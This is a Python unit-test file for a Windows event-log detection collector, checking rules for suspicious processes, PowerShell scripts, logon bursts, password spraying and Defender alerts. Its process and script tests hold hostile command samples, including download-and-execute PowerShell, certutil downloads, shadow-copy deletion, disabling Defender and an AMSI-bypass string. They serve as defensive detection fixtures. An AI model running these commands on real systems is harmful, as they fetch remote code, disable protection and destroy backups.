import json
import os
import re
import sys
import unittest
from datetime import datetime, timedelta, timezone
from unittest import mock
from xml.sax.saxutils import escape

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from arkham.alerts import AlertEngine  # noqa: E402
from arkham.collectors import event_log as ev  # noqa: E402
from arkham.ioc import IndicatorIndex  # noqa: E402

NOW = datetime(2027, 1, 1, 15, 0, tzinfo=timezone.utc)
STATE = {"cursors": {log: 0 for log in ev.LOGS}, "failures": []}
PS_EXE = "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"


def event(event_id, record=1, seconds_ago=60, **data):
    when = (NOW - timedelta(seconds=seconds_ago)).strftime("%Y-%m-%dT%H:%M:%S")
    fields = "".join(f'<Data Name="{k}">{escape(v)}</Data>'
                     for k, v in data.items())
    return ('<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">'
            f'<System><EventID>{event_id}</EventID>'
            f'<TimeCreated SystemTime="{when}.1234567Z"/>'
            f'<EventRecordID>{record}</EventRecordID>'
            '<Security UserID="S-1-5-21-1-1001"/></System>'
            f'<EventData>{fields}</EventData></Event>')


def process(command="", image=PS_EXE, parent="C:\\explorer.exe", **kwargs):
    return event(4688, NewProcessName=image, ParentProcessName=parent,
                 CommandLine=command, SubjectUserName="eve",
                 SubjectDomainName="PC", SubjectUserSid="S-1-5-21-1-1001",
                 **kwargs)


def logon(event_id, record, seconds_ago, user="eve", ip="203.0.113.5", **data):
    return event(event_id, record, seconds_ago, TargetUserName=user,
                 TargetDomainName="PC", IpAddress=ip, LogonType="3", **data)


def scan(security=(), powershell=(), sysmon=(), state=STATE, fail_on=None,
         defender=(), index=None):
    """Scan fake logs in pages. A row's position stands in for its record ID.

    `fail_on` makes that read of the Security log fail, counting from 1.
    """
    rows = {ev.SECURITY: security, ev.POWERSHELL: powershell, ev.SYSMON: sysmon,
            ev.DEFENDER: defender}
    reads = []

    def run(command):
        log = next(name for name in rows if f"'{name}'" in command)
        value = rows[log]
        reads.append(log)
        if isinstance(value, Exception):
            raise value
        if log == ev.SECURITY and reads.count(log) == fail_on:
            raise ev.CollectorError("interrupted")
        after = int(re.search(r"\$after=\[long\](\d+)", command).group(1))
        if after > len(value):
            after = 0
        page = list(value[after:after + ev.MAX_EVENTS])
        return {"Newest": len(value), "Events": page,
                "Last": after + len(page) if page else 0}
    return ev.collect("device-001", state, run=run, now=NOW, index=index)


def rules(result):
    return [f["ruleId"] for f in result[0]]


class ProcessTests(unittest.TestCase):
    def test_suspicious_commands(self):
        cases = (
            (ev.ENCODED, process("powershell.exe -nop -enc " + "QUJD" * 10)),
            (ev.OFFICE_CHILD, process(parent="C:\\Office\\WINWORD.EXE")),
            (ev.DOWNLOAD, process("certutil -urlcache -f http://x.test/a a",
                                  "C:\\Windows\\System32\\certutil.exe")),
            (ev.BACKUP_DELETE, process("vssadmin delete shadows /all",
                                       "C:\\Windows\\System32\\vssadmin.exe")),
            (ev.DEFENDER_OFF, process(
                "powershell Set-MpPreference -DisableRealtimeMonitoring $true")),
        )
        for rule, row in cases:
            with self.subTest(rule=rule):
                self.assertEqual(rules(scan([row])), [rule])

    def test_ordinary_commands_are_quiet(self):
        for command in (
            "powershell.exe -ExecutionPolicy Bypass -File C:\\build\\script.ps1",
            "powershell.exe -ep Bypass -File C:\\averylongfoldername\\x.ps1",
            "powershell Set-MpPreference -DisableRealtimeMonitoring $false",
        ):
            with self.subTest(command=command):
                self.assertEqual(rules(scan([process(command)])), [])

    def test_sysmon_and_security_share_a_resource(self):
        command = "powershell.exe -enc " + "QUJD" * 10
        sysmon = event(1, Image=PS_EXE, ParentImage="C:\\explorer.exe",
                       CommandLine=command, User="PC\\eve")
        findings = scan([process(command)], sysmon=[sysmon])[0]
        self.assertEqual(len(findings), 2)
        self.assertEqual(len({f["resourceId"] for f in findings}), 1)

    def test_secrets_are_masked(self):
        row = process("cmd /c run --password hunter2 token=abc",
                      "C:\\cmd.exe", "C:\\EXCEL.EXE")
        text = json.dumps(scan([row])[0])
        self.assertNotIn("hunter2", text)
        self.assertNotIn("token=abc", text)


class ScriptTests(unittest.TestCase):
    def test_script_rules(self):
        cases = (
            (ev.AMSI_BYPASS, "$f = 'amsiInitFailed'"),
            (ev.DOWNLOAD_RUN, "iex (New-Object Net.WebClient).DownloadString('x')"),
            (ev.DOWNLOAD_RUN, "iwr https://x.test | iex"),
        )
        for rule, text in cases:
            with self.subTest(text=text):
                row = event(4104, ScriptBlockText=text)
                self.assertEqual(rules(scan(powershell=[row])), [rule])

    def test_plain_download_is_quiet(self):
        row = event(4104, ScriptBlockText="iwr https://x.test -OutFile a.zip")
        self.assertEqual(rules(scan(powershell=[row])), [])

    def test_own_commands_do_not_trigger_rules(self):
        for log in ev.LOGS:
            row = event(4104, ScriptBlockText=ev.read_command(log, 5))
            self.assertEqual(rules(scan(powershell=[row])), [])


class LogonTests(unittest.TestCase):
    def failures(self, count, start=1, **kwargs):
        return [logon(4625, start + i, 300 - i, **kwargs) for i in range(count)]

    def test_burst_threshold(self):
        self.assertEqual(rules(scan(self.failures(9))), [])
        self.assertEqual(rules(scan(self.failures(10))), [ev.LOGON_BURST])

    def test_success_after_burst(self):
        rows = self.failures(10) + [logon(4624, 20, 100)]
        self.assertEqual(rules(scan(rows)),
                         [ev.LOGON_BURST, ev.LOGON_AFTER_BURST])

    def test_other_user_or_address_signing_in_is_quiet(self):
        rows = self.failures(10) + [logon(4624, 20, 100, user="bob"),
                                    logon(4624, 21, 100, ip="203.0.113.9")]
        self.assertEqual(rules(scan(rows)), [ev.LOGON_BURST])

    def test_burst_across_two_scans(self):
        first = scan(self.failures(6))
        state = json.loads(json.dumps(first[2]))
        second = scan([logon(4625, 10 + i, 200 - i) for i in range(4)],
                      state=state)
        self.assertEqual(rules(first) + rules(second), [ev.LOGON_BURST])

    def test_47_failures_are_one_finding(self):
        findings = scan(self.failures(47))[0]
        self.assertEqual(len(findings), 1)
        finding = findings[0]
        self.assertEqual(finding["resourceId"],
                         "logon:pc\\eve@2027-01-01T14:55:00Z")
        evidence = finding["evidence"]
        self.assertEqual(evidence["failedLogons"], 47)
        self.assertEqual(evidence["firstSeen"], "2027-01-01T14:55:00Z")
        self.assertEqual(evidence["lastSeen"], "2027-01-01T14:55:46Z")

    def test_two_separate_bursts_are_two_findings(self):
        rows = ([logon(4625, i, 5000 - i) for i in range(12)]
                + [logon(4625, 20 + i, 1000 - i) for i in range(15)])
        findings = scan(rows)[0]
        self.assertEqual([f["evidence"]["failedLogons"] for f in findings],
                         [12, 15])
        self.assertEqual(len({f["resourceId"] for f in findings}), 2)

    def test_each_account_gets_its_own_finding(self):
        rows = self.failures(10) + self.failures(11, start=20, user="bob")
        findings = scan(rows)[0]
        self.assertEqual({f["evidence"]["account"]: f["evidence"]["failedLogons"]
                          for f in findings}, {"pc\\eve": 10, "pc\\bob": 11})

    def test_burst_split_across_runs_updates_one_alert(self):
        rows = self.failures(47)
        whole = scan(rows)[0][0]
        for split in (4, 10, 20):
            with self.subTest(split=split):
                engine = AlertEngine()
                first, summary, state = scan(rows[:split])
                engine.process_scan(first, summary)
                state = json.loads(json.dumps(state))
                second, summary, _ = scan(rows, state=state)
                engine.process_scan(second, summary)
                self.assertEqual(len(first), 1 if split >= 10 else 0)
                self.assertEqual(len(second), 1)
                self.assertEqual(second[0]["resourceId"], whole["resourceId"])
                self.assertEqual(second[0]["evidence"], whole["evidence"])
                self.assertEqual(len(engine.alerts), 1)
                alert = next(iter(engine.alerts.values()))
                self.assertEqual(alert["evidence"], whole["evidence"])

    def test_finished_burst_is_not_reported_again(self):
        rows = self.failures(12)
        state = scan(rows)[2]
        self.assertEqual(scan(rows, state=state)[0], [])

    def test_collect_does_not_change_the_state_it_was_given(self):
        rows = self.failures(20)
        state = scan(rows[:12])[2]
        before = json.dumps(state)
        scan(rows, state=state)
        self.assertEqual(json.dumps(state), before)

    def test_slow_failures_are_quiet(self):
        rows = [logon(4625, i, 20000 - i * 120) for i in range(1, 15)]
        self.assertEqual(rules(scan(rows)), [])


class BurstDetailTests(unittest.TestCase):
    CHROME = "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe"

    def rows(self):
        return [logon(4625, i, 300 - i, ip="-", ProcessName=self.CHROME,
                      Status="0xC000006D",
                      SubStatus="0xC000006A" if i < 8 else "0x0")
                for i in range(12)]

    def test_programs_and_reasons_are_counted(self):
        evidence = scan(self.rows())[0][0]["evidence"]
        self.assertEqual(evidence["programs"], {self.CHROME: 12})
        self.assertEqual(evidence["failureReasons"], {
            "wrong password (0xc000006a)": 8,
            "user name or password rejected (0xc000006d)": 4})

    def test_missing_details_say_so(self):
        rows = [logon(4625, i, 300 - i, ProcessName="-") for i in range(10)]
        evidence = scan(rows)[0][0]["evidence"]
        self.assertEqual(evidence["programs"], {ev.NOT_RECORDED: 10})
        self.assertEqual(evidence["failureReasons"], {ev.NOT_RECORDED: 10})

    def test_state_from_the_previous_version_still_loads(self):
        rows = self.rows()
        state = json.loads(json.dumps(scan(rows[:10])[2]))
        del state["sprays"]
        state["failures"] = [row[:4] for row in state["failures"]]
        for burst in state["bursts"].values():
            del burst["programs"], burst["reasons"]
        evidence = scan(rows, state=state)[0][0]["evidence"]
        self.assertEqual(evidence["failedLogons"], 12)
        self.assertEqual(evidence["programs"], {self.CHROME: 2})


class SprayTests(unittest.TestCase):
    def rows(self, accounts, ago=300, **kwargs):
        return [logon(4625, i, ago - i, user=f"user{i}", **kwargs)
                for i in range(accounts)]

    def test_threshold(self):
        self.assertEqual(rules(scan(self.rows(4))), [])
        self.assertEqual(rules(scan(self.rows(5))), [ev.PASSWORD_SPRAY])

    def test_evidence(self):
        finding = scan(self.rows(30))[0][0]
        evidence = finding["evidence"]
        self.assertEqual(finding["resourceId"],
                         "spray:ip:203.0.113.5@2027-01-01T14:55:00Z")
        self.assertEqual(evidence["accountCount"], 30)
        self.assertEqual(len(evidence["accounts"]), 20)
        self.assertEqual(evidence["failedLogons"], 30)

    def test_one_account_is_not_a_spray(self):
        rows = [logon(4625, i, 300 - i) for i in range(40)]
        self.assertEqual(rules(scan(rows)), [ev.LOGON_BURST])

    def test_different_addresses_or_slow_tries_are_quiet(self):
        spread = [logon(4625, i, 300 - i, user=f"user{i}", ip=f"203.0.113.{i}")
                  for i in range(1, 9)]
        slow = [logon(4625, i, 9000 - i * 200, user=f"user{i}")
                for i in range(8)]
        self.assertEqual(rules(scan(spread)), [])
        self.assertEqual(rules(scan(slow)), [])

    def test_tries_without_an_address(self):
        finding = scan(self.rows(6, ip="-"))[0][0]
        self.assertEqual(finding["ruleId"], ev.PASSWORD_SPRAY)
        self.assertEqual(finding["evidence"]["sourceAddress"], "")
        self.assertEqual(finding["entities"], [])

    def test_two_separate_sprays(self):
        findings = scan(self.rows(6, ago=5000) + self.rows(7))[0]
        self.assertEqual([f["evidence"]["accountCount"] for f in findings],
                         [6, 7])

    def test_split_across_runs_updates_one_alert(self):
        rows = self.rows(12)
        whole = scan(rows)[0][0]
        for split in (3, 5, 8):
            with self.subTest(split=split):
                engine = AlertEngine()
                first, summary, state = scan(rows[:split])
                engine.process_scan(first, summary)
                state = json.loads(json.dumps(state))
                second, summary, _ = scan(rows, state=state)
                engine.process_scan(second, summary)
                self.assertEqual(second[0]["evidence"], whole["evidence"])
                self.assertEqual(len(engine.alerts), 1)

    def test_sign_in_from_a_spraying_address(self):
        rows = self.rows(6) + [logon(4624, 20, 100, user="newuser")]
        findings = scan(rows)[0]
        self.assertEqual([f["ruleId"] for f in findings],
                         [ev.PASSWORD_SPRAY, ev.LOGON_AFTER_BURST])
        self.assertTrue(findings[1]["evidence"]["passwordSpraying"])
        for row in (logon(4624, 20, 100, ip="203.0.113.9"),
                    logon(4624, 20, 100, ip="-")):
            self.assertEqual(rules(scan(self.rows(6) + [row])),
                             [ev.PASSWORD_SPRAY])


def detection(event_id, record=1, seconds_ago=60, name="Trojan:Win32/Test",
              guid="{ABC-1}", **fields):
    return event(event_id, record, seconds_ago, **{
        "Detection ID": guid, "Threat Name": name, "Category ID": "8",
        "Severity Name": "Severe", "Path": "file:_C:\\Temp\\bad.exe",
        "Detection User": "PC\\eve", **fields})


class DefenderTests(unittest.TestCase):
    def process(self, engine, rows, state=STATE):
        findings, summary, state = scan(defender=rows, state=state)
        return engine.process_scan(findings, summary), state

    def test_malware_is_one_high_alert_with_the_result(self):
        engine = AlertEngine()
        aid, = self.process(engine, [
            detection(1116), detection(1117, 2, 50, **{"Action ID": "2"})])[0]
        alert = engine.alerts[aid]
        self.assertEqual(alert["ruleId"], ev.MALWARE_FOUND)
        self.assertEqual(alert["severity"], "high")
        self.assertEqual(alert["evidence"]["outcome"], "quarantined")
        self.assertIn({"id": "path:c:\\temp\\bad.exe", "role": "target"},
                      alert["entities"])

    def test_pua_is_medium_by_name_or_category(self):
        for row in (detection(1116, name="PUA:Win32/Test"),
                    detection(1116, name="App", **{"Category ID": "27"})):
            engine = AlertEngine()
            aid, = self.process(engine, [row])[0]
            self.assertEqual(engine.alerts[aid]["category"], "pua")
            self.assertEqual(engine.alerts[aid]["severity"], "medium")

    def test_failed_clean_up_in_a_later_scan_notifies_again(self):
        engine = AlertEngine()
        rows = [detection(1116)]
        first, state = self.process(engine, rows)
        engine.acknowledge(first[0])
        rows.append(detection(1119, 2, 30, **{"Error Description": "denied"}))
        aid, = self.process(engine, rows, state)[0]
        alert = engine.alerts[aid]
        self.assertEqual(alert["ruleId"], ev.THREAT_NOT_REMOVED)
        self.assertEqual(alert["evidence"]["error"], "denied")
        self.assertEqual(len(engine.incidents), 1)

    def test_separate_detections_are_separate_alerts(self):
        ids, _ = self.process(AlertEngine(), [
            detection(1116), detection(1116, 2, guid="{ABC-2}")])
        self.assertEqual(len(ids), 2)

    def test_incomplete_event_still_alerts(self):
        finding, = scan(defender=[event(1116, 7)])[0]
        self.assertEqual(finding["resourceId"], "detection:record-7")
        self.assertEqual(finding["evidence"]["threatName"], "unknown threat")

    def test_unreadable_defender_log_is_an_error(self):
        summary = scan(defender=ev.CollectorError("denied"))[1]
        self.assertEqual(set(summary["errors"]), set(ev.CATEGORIES))


class LookupTests(unittest.TestCase):
    LIST = IndicatorIndex(["domain:bad.example"])

    def lookup(self, name, record=1):
        return event(22, record, QueryName=name, Image="C:\\evil.exe",
                     User="PC\\eve")

    def test_listed_domain_is_one_medium_alert(self):
        findings, summary, _ = scan(
            sysmon=[self.lookup("BAD.example"), self.lookup("bad.example", 2)],
            index=self.LIST)
        engine = AlertEngine()
        aid, = engine.process_scan(findings, summary)
        alert = engine.alerts[aid]
        self.assertEqual(alert["ruleId"], ev.LISTED_DOMAIN)
        self.assertEqual(alert["resourceId"], "domain:bad.example")
        self.assertEqual(alert["severity"], "medium")
        self.assertEqual(alert["occurrences"], 2)
        self.assertEqual(alert["evidence"]["seenIn"], ["C:\\evil.exe"])

    def test_other_lookups_are_quiet(self):
        rows = [self.lookup(name) for name in
                ("good.example", "x.bad.example", "printer", "")]
        self.assertEqual(scan(sysmon=rows, index=self.LIST)[0], [])
        self.assertEqual(scan(sysmon=[self.lookup("bad.example")])[0], [])


class ScanTests(unittest.TestCase):
    def test_first_scan_only_sets_cursors(self):
        commands = []

        def run(command):
            commands.append(command)
            return {"Newest": 7, "Last": 0, "Events": []}
        _, _, state = ev.collect("device-001", run=run, now=NOW)
        self.assertEqual(set(state["cursors"].values()), {7})
        self.assertFalse(any("EventRecordID" in c for c in commands))

    def test_reads_every_page(self):
        for count in (47, 50):
            rows = [logon(4625, i, 300 - i) for i in range(count)]
            with self.subTest(count=count), \
                    mock.patch.object(ev, "MAX_EVENTS", 10):
                findings, summary, state = scan(rows)
                self.assertEqual(summary["moreWaiting"], [])
                self.assertEqual(state["cursors"][ev.SECURITY], count)
                self.assertEqual(
                    [f["evidence"]["failedLogons"] for f in findings], [count])

    def test_interrupted_read_resumes_where_it_stopped(self):
        rows = [logon(4625, i, 300 - i) for i in range(47)]
        with mock.patch.object(ev, "MAX_EVENTS", 10):
            _, summary, state = scan(rows, fail_on=3)
            self.assertEqual(summary["moreWaiting"], [ev.SECURITY])
            self.assertEqual(summary["status"], "partial")
            self.assertIn(ev.LOGON_BURST, summary["errors"])
            self.assertEqual(state["cursors"][ev.SECURITY], 20)
            findings, summary, _ = scan(rows, state=state)
        self.assertEqual(summary["moreWaiting"], [])
        self.assertEqual(findings[0]["evidence"]["failedLogons"], 47)

    def test_stuck_read_stops(self):
        def run(command):
            return {"Newest": 9, "Last": 0, "Events": [event(1102)]}
        with mock.patch.object(ev, "MAX_EVENTS", 1):
            _, summary, _ = ev.collect("device-001", STATE, run=run, now=NOW)
        self.assertEqual(summary["status"], "failed")
        self.assertEqual(summary["moreWaiting"], list(ev.LOGS))

    def test_unreadable_log_keeps_its_cursor(self):
        denied = ev.CollectorError("denied")
        _, summary, state = scan(denied, sysmon=denied)
        self.assertEqual(state["cursors"][ev.SECURITY], 0)
        self.assertEqual(summary["status"], "partial")
        self.assertIn(ev.LOG_CLEARED, summary["errors"])
        self.assertIn(ev.DEFENDER_OFF, summary["completedRuleIds"])

    def test_missing_sysmon_is_reported_as_reduced_coverage(self):
        summary = scan(sysmon=ev.CollectorError("not found"))[1]
        self.assertEqual(summary["status"], "partial")
        self.assertEqual(summary["errors"], {})
        self.assertEqual(set(summary["reducedCoverage"]), {
            ev.ENCODED, ev.OFFICE_CHILD, ev.DOWNLOAD, ev.BACKUP_DELETE,
            ev.DEFENDER_OFF})
        for rule, reason in summary["reducedCoverage"].items():
            self.assertIn(rule, summary["completedRuleIds"])
            self.assertIn("Sysmon", reason)

    def test_all_logs_readable_is_success(self):
        summary = scan()[1]
        self.assertEqual(summary["status"], "success")
        self.assertEqual(summary["reducedCoverage"], {})

    def test_bad_event_is_counted_not_fatal(self):
        findings, summary, _ = scan(["<Event", event(1102)])
        self.assertEqual(summary["unreadableEvents"], 1)
        self.assertEqual(len(findings), 1)

    def test_alerts_and_replay(self):
        engine = AlertEngine()
        row = event(1102, seconds_ago=-3600)  # clock was set back
        findings, summary, _ = scan([row])
        ids = engine.process_scan(findings, summary)
        self.assertEqual(len(ids), 1)
        findings, summary, _ = scan([row])
        self.assertEqual(engine.process_scan(findings, summary), [])
        self.assertEqual(engine.alerts[ids[0]]["occurrences"], 1)


if __name__ == "__main__":
    unittest.main()
